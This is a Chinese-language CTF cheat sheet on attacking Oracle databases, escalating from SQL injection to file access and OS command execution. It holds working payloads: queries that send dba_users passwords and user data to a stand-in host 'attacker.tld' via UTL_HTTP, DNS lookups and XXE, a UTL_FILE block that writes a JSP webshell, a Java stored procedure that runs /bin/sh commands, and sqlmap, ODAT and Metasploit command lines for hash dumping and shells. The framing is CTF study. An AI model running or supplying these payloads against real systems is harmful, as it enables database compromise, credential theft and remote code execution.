---
title: "CTF Web - Oracle PL/SQL 与 Java 存储过程"
categories: ["web"]
topics:
  - "PL/SQL 匿名块与 EXECUTE IMMEDIATE 动态 SQL 注入"
  - "UTL_HTTP/UTL_TCP/UTL_INADDR 与 XXE 出网"
  - "UTL_FILE 与目录对象、BFILE 读写"
  - "CREATE JAVA SOURCE 到 OS 命令执行"
  - "DBMS_XMLGEN/DBMS_XMLQUERY 与错误回显"
signals:
  - "报错文本含 ORA-00933 / ORA-01756 / ORA-00942"
  - "错误页出现 ORA-06550 与 PLS-00201 前缀"
  - "报错原文 ORA-24247: network access denied by access control list"
  - "报错原文 ORA-29280 invalid directory path 或 ORA-29283 invalid file operation"
  - "参数回显为单行单列的 1，符合 dual 表查询形状"
  - "页面含 javax.faces.ViewState 隐藏域（JSF/ADF 中间件）"
  - "可读出 v$version 返回 Oracle Database 19c 等 banner"
load_when: "目标报错带 ORA- 前缀、确认是 Oracle 后需要从 SQLi 升级到文件读写或 OS 命令执行时加载本文"
---

# CTF Web - Oracle PL/SQL 与 Java 存储过程

> **适用版本**：Oracle Database 10g–23ai（DBMS_XMLQUERY 在 12c 后逐步被 DBMS_XMLGEN 取代；UTL_HTTP/UTL_TCP 的 ACL 强制自 11g 起；OJVM 权限收紧自 11g 起逐版本加强）
> **最后更新**：2026-12-13
> **覆盖**：PL/SQL 注入上下文、动态 SQL、UTL_* 出网与文件读写、Java 存储过程执行 OS 命令、XML 包回显、权限与版本判定
> **参考**：Oracle 官方文档 PL/SQL Language Reference、PL/SQL Packages and Types Reference、Java Developer's Guide、ODAT、sqlmap

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

- 看到 `ORA-00933: SQL command not properly ended`，说明目标是 Oracle——MySQL/PostgreSQL 的同类错误措辞完全不同，这条几乎是确定性指纹。
- 看到 `ORA-01756: quoted string not properly terminated`，说明单引号没闭合，Oracle 的注入点通常因此暴露。
- 看到 `ORA-06550: line N, column M:` 后接 `PLS-00201: identifier '...' must be declared`，说明注入内容被送进了 PL/SQL 编译器，而不是纯 SQL 解析器——这条路径能写匿名块。
- 看到 `ORA-00942: table or view does not exist`，说明 SQL 解析通过但对象不存在，是最常见的「注入语句结构正确」信号。
- 看到 `ORA-24247: network access denied by access control list (ACL)`，说明 `UTL_HTTP`/`UTL_TCP` 已被调用但被 11g+ 的 ACL 拦截，需要换目录/换包。
- 看到 `ORA-29273: HTTP request failed`，说明 ACL 已放行、代码已执行，失败在网络可达性或 DNS 上，方向是对的。
- 看到 `ORA-29280: invalid directory path`，说明 `UTL_FILE` 用到不存在的目录对象，需要先枚举 `ALL_DIRECTORIES`。
- 看到 `ORA-29283: invalid file operation`，说明目录对象有效但文件名/权限不合法，换成短文件名、换已有文件再试。
- 看到参数在页面上回显为单列 `1`、且 `' AND 1=1--` 与 `' AND 1=2--` 结果不同，说明是标准 dual 表查询，UNION 需要凑列数。
- 看到 `v$version`、`product_component_version` 能直接读出，说明当前账号已有相当权限，通常远离最小权限配置。
- 看到响应里带 `javax.faces.ViewState` 或 `AdfFacesContext`，说明是 Oracle 中间件（WebLogic/AF）栈，SQLi 之外还可以考虑 Java 反序列化面。

判读之后按下表决定下一步：

- 看到匿名块可编译（`ORA-06550` 而非 `ORA-00933`）→ 走 PL/SQL 路线，用 `EXECUTE IMMEDIATE` 执行 DDL 与命令。
- 看到分号可用但只允许单语句 → 放弃堆叠，改用函数调用或 `DBMS_XMLGEN.GETXML` 把结果塞进一列。
- 看到 ACL 报错 → 立刻枚举 `DBA_NETWORK_ACLS`/`ALL_DIRECTORIES`，确定可用目标与端口，别硬试。
- 看到 `ORA-29257: host ... unknown` → 出网已成功，只是目标域名解析失败，换成自己的 DNS 域名即可外带。
- 看到 `session_privs` 可读且含 `CREATE ANY DIRECTORY` → 直接建目录对象，UTL_FILE 写 webshell。
- 看到 `CREATE PROCEDURE` 与 Java 权限具备 → 走 `CREATE JAVA SOURCE`，这是最干净的 OS 命令路线。
- 看到 `CREATE JAVA SOURCE` 报权限错 → 退到 `DBMS_SCHEDULER` 建 EXECUTABLE job，或找 PUBLIC 授权的高权包。
- 看到 XML 相关包可执行 → 试 `DBMS_XMLGEN.GETXML` 回显与 XXE 出网，绕过 ACL。

### 补测顺序（按序执行，命中即止）

1. `SELECT banner FROM v$version WHERE ROWNUM=1;` 确认版本与补丁层级。
2. `SELECT USER, SYS_CONTEXT('USERENV','CURRENT_SCHEMA') FROM dual;` 确认登录用户与当前 schema 是否分离。
3. `SELECT * FROM session_privs;` 与 `SELECT * FROM session_roles;` 拿系统权限与角色清单。
4. `SELECT directory_name, directory_path FROM all_directories;` 找可用的 `UTL_FILE` 落点。
5. `SELECT grantee, table_name, privilege FROM all_tab_privs WHERE grantee='PUBLIC' AND privilege='EXECUTE' AND ROWNUM<50;` 找 PUBLIC 可执行的高权包。
6. `SELECT * FROM dba_network_acls;`（有权限时）确认 ACL 允许的主机与端口范围。

## 核心知识点

### PL/SQL 注入面与 EXECUTE IMMEDIATE

- Oracle 的纯 SQL 上下文不支持堆叠多条 SELECT，但 PL/SQL 匿名块 `BEGIN ... END;` 可以，注入点若能进入块内就有多语句能力。
- 动态 SQL 有两个入口：`EXECUTE IMMEDIATE 'sql'` 与 `DBMS_SQL.PARSE/EXECUTE`；两者都能被拼接注入，前者更常见。
- `EXECUTE IMMEDIATE` 不能直接返回结果集，取单值用 `EXECUTE IMMEDIATE ... INTO var`，取多行用 `OPEN cur FOR`。
- DDL（`CREATE TABLE`、`CREATE DIRECTORY`）在 PL/SQL 里只能通过 `EXECUTE IMMEDIATE` 执行，这是提权链必需的一环。
- 绑定变量 `USING` 是正统防御；CTF 里常见的漏洞是只对部分参数用了 `USING`，另一部分直接 `||` 拼接。
- `DBMS_ASSERT.ENQUOTE_LITERAL`/`SIMPLE_SQL_NAME` 是官方缓解，绕过点通常是对象名走 `SIMPLE_SQL_NAME` 但值没走，或者反过来。
- `q'[...]'` 引用语法可以不转义单引号，`q'!...!'`、`q'{...}'` 都能绕开只拦 `'` 的 WAF。
- `CHR()`、`||`、`INITCAP` 之类的字符串构造可以绕关键字黑名单；`CHR(117)||CHR(116)||CHR(108)` 等价 `utl`。
- 匿名块报错会带行号（`ORA-06550: line 1, column 7`），可以据此定位拼接点，也能做基于错误的盲注。
- `AUTHID CURRENT_USER` 的过程以调用者权限运行，`AUTHID DEFINER` 以 owner 权限运行；后者若 owner 是 SYS/DBA，就是提权入口。
- `ALTER SESSION SET CURRENT_SCHEMA=x` 只改解析上下文不改权限，常被误当作提权手段。

```sql
-- 注入点位于 PL/SQL 块内时的典型形态
BEGIN
  EXECUTE IMMEDIATE 'SELECT COUNT(*) FROM all_users WHERE username = '''
    || :user_input || '''';
END;
/
-- 无回显时用错误或时间做布尔位
BEGIN
  IF (SELECT COUNT(*) FROM session_privs WHERE privilege LIKE '%DIRECTORY%') > 0
  THEN DBMS_LOCK.SLEEP(3); END IF;
END;
/
```

### 数据外带：UTL_HTTP、UTL_TCP、UTL_INADDR 与 XXE

- `UTL_HTTP.REQUEST(url)` 是最直接的 HTTP 外带，返回值只保留前 2000 字节，长内容要用 `UTL_HTTP.REQUEST_PIECES`。
- 11g 起网络访问受 ACL 控制，未授权报 `ORA-24247`；授权需要 `DBMS_NETWORK_ACL_ADMIN.CREATE_ACL` + `ASSIGN_ACL`，或由 DBA 预先配好。
- `UTL_TCP.OPEN_CONNECTION(host, port)` 更底层，同样受 ACL；可以打内网任意 TCP 服务，做端口探测。
- `UTL_INADDR.GET_HOST_ADDRESS(name)` 走 DNS 解析，很多版本不受 ACL 约束，是最常用的 DNS 外带通道；失败时抛 `ORA-29257`，主机名原样出现在错误里。
- DNS 外带的长度限制是单个 label 63 字节，长数据要 `substr` 切段并按序号拼回。
- `UTL_SMTP`、`UTL_MAIL` 也能发起网络连接，ACL 放行邮件端口时可用；失败报 `ORA-29279` 一类连接错误。
- `HTTPURITYPE('http://...').GETCLOB()` 是另一条 HTTP 客户端路径，底层与 UTL_HTTP 不同，ACL 行为需要单独实测。
- XXE：`XMLType` 解析带外部实体的文档时会去取 `SYSTEM` 指向的 URL，构造 `<!ENTITY % x SYSTEM "http://attacker/">` 即可从数据库主机发起请求。
- `DBMS_LDAP` 可以发起 LDAP 连接，部分版本不受 ACL 管辖，是 HTTP 被封时的备选。
- 外带失败的判据要分清：`ORA-24247` 是 ACL 拒绝，`ORA-29273` 是已放行但网络不可达，`ORA-29257` 是 DNS 解析失败。

```sql
-- HTTP 外带
SELECT UTL_HTTP.REQUEST('http://attacker.tld/?d='||(SELECT password FROM dba_users WHERE rownum=1)) FROM dual;
-- DNS 外带（不受 ACL 时可用）
SELECT UTL_INADDR.GET_HOST_ADDRESS((SELECT user FROM dual)||'.attacker.tld') FROM dual;
-- XXE 外带
SELECT extractvalue(xmltype('<?xml version="1.0"?><!DOCTYPE r [<!ENTITY % p SYSTEM "http://attacker.tld/x">%p;]><r/>'),'/r') FROM dual;
```

### UTL_FILE、目录对象与 BFILE

- `UTL_FILE` 只能操作 `ALL_DIRECTORIES` 中已定义的目录对象，不能任意绝对路径，这是它与 PostgreSQL `pg_read_file` 的核心差异。
- 建目录对象：`CREATE DIRECTORY d AS '/tmp'`，需要 `CREATE ANY DIRECTORY` 系统权限，通常只有 DBA 具备。
- 常见内置目录是 `DATA_PUMP_DIR`，多数实例存在且指向一个真实目录，是无需 DDL 权限的默认落点。
- 写文件三步：`UTL_FILE.FOPEN(dir,'f','W')` → `PUT_LINE(file, text)` → `FCLOSE(file)`；追加用 `'A'`，读用 `'R'`。
- 读文件：`FOPEN(...,'R')` 后循环 `GET_LINE`，单行上限受 `max_linesize` 限制（默认 1024，可到 32767）。
- 写入文件的属主是 oracle OS 用户，权限受 umask 影响；落 web 根之前先确认目录对该用户可写。
- 相对路径 `../` 在部分版本未做规范化，`FOPEN('DATA_PUMP_DIR','../dbs/x.txt','W')` 可能逃出目录对象（需版本实测）。
- `UTL_FILE.FRENAME`、`FREMOVE`、`FCOPY` 可以做改名、删除、复制，用于覆盖已有文件或清理痕迹。
- `BFILE` 是只读的外部文件句柄：`BFILENAME('DIR','file')` + `DBMS_LOB.FILEOPEN/LOADFROMFILE`，能绕开 `UTL_FILE` 的行长度限制读大文件。
- `DBMS_LOB.CREATETEMPORARY` + `LOADFROMFILE` 可以把整个文件读进 CLOB，再 `substr` 分段外带。
- 失败判据：`ORA-29280` 是目录对象不存在，`ORA-29283` 是路径/权限非法，两者处理方式完全不同。

### CREATE JAVA SOURCE 到 OS 命令执行

- Oracle 库内 JVM（OJVM）允许把 Java 源码编译进数据库：`CREATE OR REPLACE AND RESOLVE JAVA SOURCE NAMED "S" AS public class C { ... }`。
- 编译后的类要用 `CREATE FUNCTION ... AS LANGUAGE JAVA NAME 'C.run(java.lang.String) return java.lang.String'` 暴露成 PL/SQL 函数，注意这里写的是类名而非 source 名。
- 权限门：需要 `CREATE PROCEDURE` 以及 Java 相关权限（`JAVAUSERPRIV`/`JAVASYSPRIV`，具体取决于版本与授权），DBA 默认具备。
- `Runtime.getRuntime().exec()` 以 oracle OS 用户执行命令；要拿输出必须读 `Process.getInputStream()`，否则只拿到退出码。
- OJVM 自带沙箱策略（`java.security`），默认只放开有限的 `FilePermission`/`SocketPermission`，越权报 `java.security.AccessControlException`。
- `DBMS_JAVA.GRANT_PERMISSION('USER','java.io.FilePermission','<<ALL FILES>>','read,write')` 可以放开文件权限，本身需要高权。
- `DBMS_JAVA.SET_OUTPUT(n)` 把 `System.out` 重定向到 `DBMS_OUTPUT`，配合 `SET SERVEROUTPUT ON` 可以直接回显。
- `DBMS_JAVA.RUNJAVA('...')` 可以运行已存在的类；`DBMS_JAVA.EXPORT_RESOURCE`/`IMPORT_RESOURCE` 在库与文件系统之间搬类文件。
- 已编译类在 `USER_JAVA_CLASSES`/`ALL_JAVA_CLASSES`，源码在 `USER_JAVA_SOURCES`/`ALL_JAVA_SOURCES`，可用于判断是否已有可用后门。
- 每次修改源码要 `ALTER JAVA SOURCE "S" COMPILE` 重编，否则执行的是旧字节码。
- 沙箱收紧是逐版本推进的：11g 起 OJVM 权限模型换代，12c/19c 继续收紧，老版本能直接用的模式在新版本上会报权限异常。

```sql
CREATE OR REPLACE AND RESOLVE JAVA SOURCE NAMED "Cmd" AS
public class Cmd {
  public static String run(String c) throws Exception {
    java.lang.Process p = Runtime.getRuntime().exec(new String[]{"/bin/sh","-c",c});
    java.io.BufferedReader r = new java.io.BufferedReader(new java.io.InputStreamReader(p.getInputStream()));
    StringBuilder sb = new StringBuilder(); String l;
    while ((l = r.readLine()) != null) sb.append(l).append("\n");
    return sb.toString();
  }
}
/
CREATE OR REPLACE FUNCTION f_cmd(c VARCHAR2) RETURN VARCHAR2
  AS LANGUAGE JAVA NAME 'Cmd.run(java.lang.String) return java.lang.String';
/
SELECT f_cmd('id') FROM dual;
```

### DBMS_XMLGEN、DBMS_XMLQUERY 与错误回显

- `DBMS_XMLGEN.GETXML('select ...')` 把任意结果集转成 CLOB，是「没有 UNION 回显时把数据塞进一列」的标准手段。
- `DBMS_XMLQUERY.GETXML(query)` 能力类似，是更老的包；12c 之后官方主推 `DBMS_XMLGEN`，但旧实例上 `DBMS_XMLQUERY` 仍在。
- 用法形态：`SELECT DBMS_XMLGEN.GETXML('select user from dual') FROM dual;`，返回的 CLOB 可直接当字符串读。
- CLOB 在 UNION 里要 `to_char()` 或 `substr()` 截断，否则受 4000 字节的 SQL 字符串上限限制。
- `DBMS_XMLGEN.SETNULLHANDLING`/`SETROWSETTAG` 可以调整输出结构，避免列名与标签干扰解析。
- 错误回显路线：`UTL_INADDR.GET_HOST_ADDRESS((SELECT ...))` 会抛 `ORA-29257`，把查询结果拼进主机名带回错误文本。
- `CTXSYS.DRITHSX.SN(user, 'x')` 会抛 `ORA-20000` Oracle Text 错误并回显参数内容，长度约 200 字节，长内容要分段。
- 错误回显通常一次只能带一段，用 `substr(v,1,20)`、`substr(v,21,40)` 分段拼；回显长度受错误消息长度限制。
- 判断包是否可用：`SELECT object_name, object_type, status FROM all_objects WHERE object_name IN ('DBMS_XMLGEN','DBMS_XMLQUERY','DRITHSX');`。
- 普通用户执行 SYS 拥有的包（PUBLIC 授权）不等于提权，只是多了一条数据出入通道，别把「能调包」当成「是 DBA」。

| 场景 | 判据 | 动作 |
| --- | --- | --- |
| 有 UNION 回显 | 列数已定位、报错可见 | `UNION SELECT DBMS_XMLGEN.GETXML('...') FROM dual` |
| 只有布尔差 | `' AND 1=1--` 与 `' AND 1=2--` 结果不同 | `CASE WHEN ... THEN 1/0 END` 造错，或用 `DBMS_LOCK.SLEEP` |
| 无回显但能出网 | `UTL_HTTP` 不报 ORA-24247 | DNS/HTTP 外带，优先 `UTL_INADDR` |
| ACL 全面拦截 | 所有 UTL_* 都报 ORA-24247 | 转 XXE（`XMLType`）或 `DBMS_LDAP` |
| 有目录对象 | `ALL_DIRECTORIES` 非空 | UTL_FILE 写 webshell 到站点目录 |
| 有 Java 权限 | `CREATE JAVA SOURCE` 成功 | 编译带 `Runtime.exec` 的类，暴露成函数 |

### 权限判定与版本识别

- `SELECT * FROM session_privs;` 是当前会话的系统权限全量，`CREATE ANY DIRECTORY`、`CREATE PROCEDURE`、`CREATE JOB` 一眼可见。
- `session_roles` 看已启用角色，`user_role_privs` 看被授予的角色（含 `DEFAULT_ROLE` 标记），两者差异说明有角色未启用。
- `SELECT * FROM all_directories;` 必查——`UTL_FILE`/`BFILE` 的全部落点都由它决定。
- `SELECT * FROM all_tab_privs WHERE grantee IN (USER,'PUBLIC');` 找 PUBLIC 可执行的高权包，这是低权账号的主要提权面。
- 版本：`SELECT banner FROM v$version;`，或 `SELECT product, version FROM product_component_version;`。
- 实例信息：`SELECT instance_name, host_name, version, startup_time FROM v$instance;`，`host_name` 直接给出数据库主机名。
- `USER` 是当前 schema，`SYS_CONTEXT('USERENV','CURRENT_USER')` 是当前执行用户，两者不同说明正处在 DEFINER 上下文。
- `SYS_CONTEXT('USERENV','ISDBA')` 返回 `TRUE`/`FALSE`，是判断 DBA 身份最省事的一条。
- `SELECT COUNT(*) FROM dba_users;` 能成功通常意味着已有 DBA 视图权限，基本等于拿到 DBA。
- ACL 视图：`DBA_NETWORK_ACLS` 给主机/端口白名单，`DBA_NETWORK_ACL_PRIVILEGES` 给具体用户授权，决定 UTL_HTTP 能打哪里。
- 版本差异会影响可用性：10g 无 ACL 限制、`DBMS_XMLQUERY` 全盛；11g 引入 ACL 与 OJVM 权限模型；12c+ 收紧 `DBMS_JAVA` 授权。

## 攻击链与解题流程

### Step 1 确认 Oracle 与注入上下文

**目的**：先确定能不能进 PL/SQL 块，这决定后面是「单语句函数调用」还是「匿名块多语句」。

**命令**：`' AND 1=1--`、`' AND 1=2--` 各打一次；再打 `' AND 1=(SELECT COUNT(*) FROM all_users WHERE rownum=1)--` 看是否报 `ORA-00933` 之外的错。

**失败分支**：报 `ORA-01756` 说明引号被转义，换 `q'[...]'` 或 `CHR(39)` 拼接；报 `ORA-00933` 说明注入点被参数化在单语句内，只能走函数调用；错误全被吞掉就转时间盲注 `DBMS_LOCK.SLEEP`。

### Step 2 判定权限与可用落点

**目的**：把「读文件」「建目录」「建 Java」「建 job」四种能力分开确认，选成本最低的一条。

**命令**：`SELECT * FROM session_privs;` 与 `SELECT directory_name, directory_path FROM all_directories;`

**失败分支**：`session_privs` 无可读权限就改用 `SELECT * FROM user_sys_privs;`（只列直接授予）；`all_directories` 为空时 `DATA_PUMP_DIR` 往往仍可用，直接 `UTL_FILE.FOPEN('DATA_PUMP_DIR',...)` 试；都不行就转向 `DBMS_XMLGEN` 回显 + 出网。

### Step 3 建立数据通道（回显或外带）

**目的**：先能把任意 SQL 结果带出来，后续所有文件内容与命令输出都依赖这条通道。

**命令**：`SELECT DBMS_XMLGEN.GETXML('select user from dual') FROM dual;`；若 ACL 放行则改用 `SELECT UTL_HTTP.REQUEST('http://attacker/?d='||(SELECT user FROM dual)) FROM dual;`

**失败分支**：`DBMS_XMLGEN` 报 `ORA-00904` 说明包不可执行，换 `DBMS_XMLQUERY.GETXML`；外带报 `ORA-24247` 就查 `DBA_NETWORK_ACLS` 找已放行的主机与端口，实在没有就转 XXE；两者都不行则退回 `ORA-29257` 错误回显，逐 20 字节分段。

### Step 4 落地文件或执行命令

**目的**：把数据通道升级为命令执行，优先选不需要重启、不需要文件系统的路线。

**命令**：

```sql
-- 路线 A：Java 存储过程（最干净）
CREATE OR REPLACE AND RESOLVE JAVA SOURCE NAMED "X" AS
public class X { public static String r(String c) throws Exception {
  java.lang.Process p = Runtime.getRuntime().exec(new String[]{"/bin/sh","-c",c});
  return new java.util.Scanner(p.getInputStream()).useDelimiter("\\A").next(); } }
/
CREATE OR REPLACE FUNCTION fx(c VARCHAR2) RETURN VARCHAR2
  AS LANGUAGE JAVA NAME 'X.r(java.lang.String) return java.lang.String';
/
SELECT fx('id') FROM dual;
-- 路线 B：UTL_FILE 写 webshell（需目录对象指向站点根）
DECLARE f UTL_FILE.FILE_TYPE;
BEGIN f := UTL_FILE.FOPEN('DATA_PUMP_DIR','s.jsp','W');
  UTL_FILE.PUT_LINE(f,'<% Runtime.getRuntime().exec(request.getParameter("c")); %>');
  UTL_FILE.FCLOSE(f); END;
/
```

**失败分支**：Java 创建报权限错就转 `DBMS_SCHEDULER.CREATE_JOB(job_type=>'EXECUTABLE')`（需 `CREATE EXTERNAL JOB`，且外部作业代理在跑）；目录对象不可写就换 `BFILE` 只读路线先把 flag 读出来；两条都不通就回到 Step 3，用出网把 `UTL_FILE.GET_LINE` 的内容直接外发。

### Step 5 横向与持久化

**目的**：从单库扩到实例级，或借数据库凭据跳到其他系统。

**命令**：`SELECT * FROM dba_users WHERE account_status='OPEN';` 配合 `SELECT username, password FROM dba_users;`（10g/11g 早期可读哈希），再对哈希做离线爆破。

**失败分支**：`dba_users` 不可读就查 `all_users` 与 `user_users`（只给名字）；拿到哈希但爆不出就转 `CREATE DATABASE LINK`（需 `CREATE DATABASE LINK` 权限）连其他库；仍不行就用 `UTL_FILE` 读 `$ORACLE_HOME/network/admin/tnsnames.ora` 与监听配置，找下一跳。

## 常见变体与绕过

- **匿名块堆叠**：把注入语句包进 `BEGIN ... END;` 从而执行多条语句；判据是同一次请求里 `CREATE TABLE` 与 `SELECT` 都生效。
- **q 引用绕引号过滤**：`q'[payload]'` 不需要转义内部单引号；判据是带 `'` 的 payload 不再触发 `ORA-01756`。
- **CHR 拼接绕关键字**：`CHR(117)||CHR(116)||CHR(108)` 拼出 `utl`；判据是同样功能但 WAF 不再拦截。
- **DNS 外带（UTL_INADDR）**：走解析器而不是 TCP，绕过 HTTP ACL；判据是 `ORA-29257` 错误里出现自己域名。
- **HTTP 外带（UTL_HTTP）**：ACL 放行时最直接；判据是外带服务器 200 日志里出现目标库的用户名。
- **XXE 出网（XMLType）**：借 XML 解析器发起请求，绕开 UTL_* 的 ACL；判据是 UTL 全被拦但 XML 解析触发 DNS 查询。
- **Java source 直接执行**：`Runtime.exec` 以 oracle 用户跑命令；判据是 `fx('id')` 返回 `uid=... oracle`。
- **DBMS_JAVA 放开沙箱**：`GRANT_PERMISSION` 补足 `FilePermission`；判据是先报 `AccessControlException`，授权后同一调用成功。
- **DBMS_SCHEDULER 外部作业**：`job_type=>'EXECUTABLE'` 直接在主机跑二进制；判据是 `USER_SCHEDULER_JOB_RUN_DETAILS` 出现成功记录。
- **DBMS_XMLGEN 单列回显**：把整张表塞进一个 CLOB 列；判据是无 UNION 回显时仍能读到 `dba_users` 内容。
- **AUTHID DEFINER 提权**：低权用户调用 SYS 拥有的 DEFINER 过程；判据是过程内 `SYS_CONTEXT('USERENV','CURRENT_USER')` 返回 owner 而非调用者。

## 工具与脚本模板

- `sqlplus -S user/pass@host:1521/ORCL`：最原始的交互入口，`-S` 静默模式便于脚本。
- `sqlplus -S / as sysdba`：本地 DBA 直连，CTF 里常见于数据库容器内部。
- `nmap -p 1521 -sV --script oracle-tns-version <host>`：拿 TNS 监听版本与实例名。
- `sqlmap -r req.txt -p id --dbms=Oracle --level 5 --risk 3`：显式 DBMS，减少把 ORA 报错误判成别的库。
- `sqlmap -r req.txt -p id --sql-shell`：交互式执行，支持 `SELECT ... FROM dual` 形态。
- `sqlmap -r req.txt -p id --os-shell`：需要 Java 权限，底层创建 Java source 执行命令。
- `odat all -s <host> -p 1521 -U <user> -P <pass> -d ORCL`：把 sid 枚举、口令爆破、提权模块一次跑完。
- `odat java -s <host> -p 1521 -U <user> -P <pass> -d ORCL --exec "id"`：单独用 Java 模块执行命令。
- `odat utlhttp -s <host> --get-version`：验证 ACL 与 UTL_HTTP 可用性。
- `msfconsole -q -x "use auxiliary/admin/oracle/oracle_sql; set RHOSTS <host>; set SID ORCL; run"`：批量读取库信息与哈希。
- `python3 -c "import oracledb; print(oracledb.connect(user='u',password='p',dsn='h:1521/ORCL').version)"`：验证连接与版本，替代 sqlplus。
- `interactsh-client -v`：接收 DNS/HTTP 外带，配合 `UTL_INADDR` 使用。

```python
#!/usr/bin/env python3
# 依赖: pip install oracledb
import oracledb, sys
dsn = sys.argv[1]              # host:1521/ORCL
user, pwd = sys.argv[2], sys.argv[3]
con = oracledb.connect(user=user, password=pwd, dsn=dsn)
cur = con.cursor()
def one(sql):
    cur.execute(sql); row = cur.fetchone(); return row[0] if row else None
print("ver   :", one("select banner from v$version where rownum=1"))
print("user  :", one("select sys_context('USERENV','CURRENT_USER') from dual"))
print("isdba :", one("select sys_context('USERENV','ISDBA') from dual"))
for s in ["select privilege from session_privs",
          "select directory_name||'='||directory_path from all_directories"]:
    try:
        cur.execute(s)
        for r in cur.fetchall(): print("  ", r[0])
    except Exception as e:
        print("[skip]", str(e).splitlines()[0])
try:
    cur.execute("select dbms_xmlgen.getxml('select user from dual') from dual")
    print("xmlgen:", str(cur.fetchone()[0])[:120])
except Exception as e:
    print("[xmlgen fail]", str(e).splitlines()[0])
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| `UTL_HTTP` 报 `ORA-24247` | 11g+ 的 ACL 未对该用户/主机放行 | 查 `DBA_NETWORK_ACLS` 找已放行目标；没有就转 DNS 或 XXE |
| `UTL_FILE.FOPEN` 报 `ORA-29280` | 目录对象名不存在或拼写错 | `SELECT directory_name FROM all_directories;` 用真实名字，优先试 `DATA_PUMP_DIR` |
| `FOPEN` 报 `ORA-29283` | 路径非法、文件已存在但模式冲突、或 OS 权限不足 | 换短文件名、换 `'A'` 追加模式、先 `FREMOVE` 再建 |
| `CREATE JAVA SOURCE` 报权限不足 | 缺 `CREATE PROCEDURE` 或 Java 权限 | 改走 `DBMS_SCHEDULER` 外部作业，或找 PUBLIC 授权包 |
| Java 执行报 `AccessControlException` | OJVM 沙箱未授予 `FilePermission`/`SocketPermission` | 用 `DBMS_JAVA.GRANT_PERMISSION` 补权限（需高权），或改用 `DBMS_SCHEDULER` |
| `DBMS_XMLGEN.GETXML` 返回 ORA-00904 | 包不存在或不可执行 | 换 `DBMS_XMLQUERY.GETXML`，或先查 `all_objects` 确认状态 |
| 外带数据被截断 | `UTL_HTTP.REQUEST` 只返回前 2000 字节，或 DNS label 限 63 字节 | 用 `substr` 分段 + 序号，HTTP 换 `REQUEST_PIECES` |
| 盲注 `DBMS_LOCK.SLEEP` 不生效 | 当前用户无 `EXECUTE` on `DBMS_LOCK` | 改用 `1/0` 造错，或 `DBMS_SESSION.SLEEP`（若可用） |

- 验证：`SELECT sys_context('USERENV','ISDBA') FROM dual` 返回 `TRUE`，才算具备 DBA 级权限，否则不要按 DBA 路线规划。
- 验证：`SELECT directory_path FROM all_directories WHERE directory_name='DATA_PUMP_DIR'` 能返回真实路径，且 `FOPEN` 后 `FCLOSE` 不报错，才算落点可用。
- 验证：`SELECT fx('id') FROM dual` 返回 `uid=...` 而不是空串，才算 Java 命令执行成功（空串通常意味着没读 stdout）。
- 验证：外带服务器日志出现目标库返回的 `USER` 值，且时间戳与请求对应，才算数据通道成立。
- 验证：`SELECT * FROM dba_users WHERE rownum=1` 成功执行，才算有 DBA 视图权限；只成功 `all_users` 则权限远低。

## 进阶方向

- 在 10g/11g/19c/23ai 四个版本上分别跑 `CREATE JAVA SOURCE` + `Runtime.exec`，记录 OJVM 沙箱报错差异，建立「版本—权限—可行命令」矩阵。
- 验证 `UTL_INADDR` 在各版本是否受 ACL 管辖，用同一 payload 对比 `ORA-24247` 与 `ORA-29257` 的出现条件。
- 研究 `DBMS_NETWORK_ACL_ADMIN` 的授权粒度（按 host/port/privilege），找出最常见的错误配置组合。
- 测试 `UTL_FILE` 的 `../` 路径在 11g/12c/19c 上的规范化行为，判断能否稳定逃出目录对象。
- 分析 `AUTHID DEFINER` 过程 + 可控 `search_path`（`ALTER SESSION SET CURRENT_SCHEMA`）的提权可行性。
- 研究 `DBMS_SCHEDULER` 外部作业的触发条件（`job_queue_processes`、外部作业代理、`CREATE EXTERNAL JOB`），验证无 Java 权限时的替代路径。
- 对 `dba_users.password` 的旧式哈希做离线爆破，验证 11g 的 `spare4` 与 10g 的 `password` 字段差异。

## 参考来源

- Oracle 官方文档：PL/SQL Language Reference（EXECUTE IMMEDIATE、AUTHID） — https://docs.oracle.com/en/database/oracle/oracle-database/19/lnpls/ （访问于 2026-12-13）
- Oracle 官方文档：PL/SQL Packages and Types Reference（UTL_FILE/UTL_HTTP/UTL_TCP/UTL_INADDR/DBMS_XMLGEN） — https://docs.oracle.com/en/database/oracle/oracle-database/19/arpls/ （访问于 2026-12-13）
- Oracle 官方文档：Java Developer's Guide（OJVM、CREATE JAVA SOURCE、DBMS_JAVA） — https://docs.oracle.com/en/database/oracle/oracle-database/19/jjdev/ （访问于 2026-12-13）
- Oracle 官方文档：SQL Reference（CREATE DIRECTORY、CREATE FUNCTION） — https://docs.oracle.com/en/database/oracle/oracle-database/19/sqlrf/ （访问于 2026-12-13）
- Oracle 官方文档：Database Security Guide（Network ACL 与最小权限） — https://docs.oracle.com/en/database/oracle/oracle-database/19/dbseg/ （访问于 2026-12-13）
- ODAT（Oracle Database Attacking Tool）项目仓库 — https://github.com/quentinhardy/odat （访问于 2026-12-13）
- sqlmap 项目仓库 — https://github.com/sqlmapproject/sqlmap （访问于 2026-12-13）
- PortSwigger Web Security Academy：SQL Injection — https://portswigger.net/web-security/sql-injection （访问于 2026-12-13）
